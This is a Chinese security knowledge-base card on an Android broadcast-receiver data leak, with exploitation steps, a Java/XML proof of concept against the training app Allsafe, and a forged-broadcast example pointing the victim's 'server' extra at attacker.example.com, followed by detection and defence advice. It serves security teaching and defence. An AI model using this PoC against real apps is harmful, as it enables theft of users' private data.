---
id: mobile-android-broadcast-query-receivers-explicit-send-data-leak
title: queryBroadcastReceivers 枚举后逐条显式 sendBroadcast：应用把敏感数据投递给所有匹配 action 的接收器，第三方应用注册同名 action 即可窃取
type: scenario
domain: mobile
path: mobile/android
technique: android-query-broadcast-receivers-explicit-send-data-leak
tags:
- android
- broadcast
- exported-component
- data-disclosure
- permission-delegation
- mobile
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1096
  verified_at: '2026-12-12T23:05:17+08:00'
  notes: 已通读全文并核对图38/39/40：InsecureBroadcastReceiver用queryBroadcastReceivers(intent,0)循环setComponent后sendBroadcast并携带server/note/notification_message、NoteReceiver exported=true处理PROCESS_NOTE且以extras中的server发起OkHttp POST，与卡片一致；dedup与导出Receiver SMS伪造卡为related非同链；无比赛名无来源字段；原文未给受影响版本不设versions；未复跑。
url: /docs/mobile/android/mobile-android-broadcast-query-receivers-explicit-send-data-leak/
draft: false
kb_aliases:
- 广播接收器枚举泄露
- queryBroadcastReceivers 敏感数据泄露
- 显式广播发给第三方
- BroadcastReceiver 权限再委托
- PROCESS_NOTE 广播窃取
---

## 一句话结论

应用为了“只发给自家接收器”，用 `PackageManager.queryBroadcastReceivers(intent, 0)` 枚举所有能匹配 action 的接收器，再对每条结果 `setComponent` 后 `sendBroadcast`；但该 API 返回的是**全系统**（含第三方应用）的接收器，且投递前没有校验接收方包名/签名，于是任何应用只要静态注册一个同 action 的导出 Receiver，就能收到含敏感数据的显式广播。

## 原理

- **广播的匹配不区分敌我**：`sendBroadcast` 按 action/category 匹配所有已注册的 Receiver，`queryBroadcastReceivers` 同样返回全系统的匹配结果。代码把 `ResolveInfo` 里的 `packageName`/`name` 直接 `setComponent`，等于把敏感 extras 逐条“精确投递”给包括攻击者在内的每一个接收器。
- **显式化不等于安全**：`setComponent` 只保证投递对象明确，不限定“对象属于自己应用”。缺少 `intent.setPackage(getPackageName())` 或 `intent.setComponent(new ComponentName(自己包, 自己类))` 的约束时，攻击者的 Receiver 也在枚举结果里。
- **权限再委托**：受害应用主动把数据交给攻击者组件，攻击者无需声明任何权限；若数据包含笔记、令牌、验证码等，就直接泄露。示例中广播 extras 带 `server`、`note`、`notification_message`，攻击者注册 action 为 `infosecadventures.allsafe.action.PROCESS_NOTE` 的 Receiver 即可拿到 `note`。
- **Android 版本影响**：Android 8.0+ 限制隐式广播的静态注册，但本场景发送的是显式广播（`setComponent`），不受该限制；Android 11+ 需要 `QUERY_ALL_PACKAGES` 或 `<queries>` 才能在枚举中看到对方包，受害应用往往已声明（示例应用声明了 `QUERY_ALL_PACKAGES`）。
- **同一应用的反向问题**：示例的导出 `NoteReceiver` 还信任外部广播里的 `server`/`note`/`notification_message`，任意应用可让它向攻击者指定的 `server` 发起 POST 并显示伪造通知——属于“导出 Receiver 信任 extras”的同类问题，见关联卡。

## 触发条件

- 应用发送广播时 extras 含敏感数据，且接收器枚举使用 `queryBroadcastReceivers` 后未限定自家包/签名。
- 攻击者应用静态注册匹配该 action 的 Receiver 且 `exported="true"`（旧 targetSdk 默认导出）。
- 受害应用具备包可见性（声明 `QUERY_ALL_PACKAGES` 或 `<queries>`），或攻击者包在其可见范围内。
- 数据在发送前未加密/未脱敏。

## 利用步骤

1. 反编译目标 APK，定位发送广播的代码：`queryBroadcastReceivers` + 循环 `setComponent` + `sendBroadcast`，记录 action 与 extras 键名。
2. 攻击应用 Manifest 注册 Receiver，`exported="true"`，intent-filter 填相同 action。
3. 在 `onReceive` 中读取 `intent.getStringExtra("note")`（或其它敏感键）并落盘/外发。
4. 触发受害应用发送广播（用户点击保存笔记等），攻击者 Receiver 即收到数据。
5. 若同时想伪造通知/让受害者外发数据，可显式向目标 `NoteReceiver` 发送带 `server`/`note`/`notification_message` extras 的广播。

## PoC

```java
// 攻击应用：注册的接收器
public class MyBroadcastReceiver extends BroadcastReceiver {
    @Override
    public void onReceive(Context context, Intent intent) {
        if ("infosecadventures.allsafe.action.PROCESS_NOTE".equals(intent.getAction())) {
            Log.d("STOLEN", intent.getStringExtra("note"));
        }
    }
}
```

```xml
<receiver android:name=".MyBroadcastReceiver" android:exported="true">
    <intent-filter>
        <action android:name="infosecadventures.allsafe.action.PROCESS_NOTE"/>
    </intent-filter>
</receiver>
```

```java
// 反向变体：向目标导出 Receiver 发送伪造 extras（显式广播）
Intent intent = new Intent();
intent.putExtra("server", "attacker.example.com");
intent.putExtra("note", "test");
intent.putExtra("notification_message", "Fake message");
intent.setComponent(new ComponentName("infosecadventures.allsafe",
        "infosecadventures.allsafe.challenges.NoteReceiver"));
sendBroadcast(intent);
```

## 变体与关联

- **限定发送范围**：把广播改为 `setPackage(getPackageName())`、显式指定自家组件，或改用 `LocalBroadcastManager`/应用内回调，第三方接收器就不会被枚举/命中。
- **自定义权限**：发送时 `sendBroadcast(intent, "signature.permission")`，接收方必须持有该 signature 权限。
- **同类卡**：导出 Receiver 信任 extras 驱动短信发送见 [[mobile-android-exported-broadcast-receiver-sms-send-forge]]；Intent 转发借权限见 [[mobile-android-intent-redirection-fileprovider-grant-uri-private-file-read]]。
- **Android 14 变化**：动态注册 Receiver 需显式声明 `RECEIVER_EXPORTED`/`RECEIVER_NOT_EXPORTED`，静态 Receiver 仍按 Manifest 的 `exported` 判定。

## 检测与防御

- **检测**：Manifest 扫描与代码审计中同时出现 `queryBroadcastReceivers` 和敏感 extras 的 `sendBroadcast`；运行时监测本应用广播被外部包接收（可对比接收方 UID）。
- **防御**：广播最小化——敏感数据不进广播；必须跨进程时用显式组件 + signature 权限 + `setPackage`；导出的 Receiver 校验调用者并拒绝外部可控的 URL/命令参数。
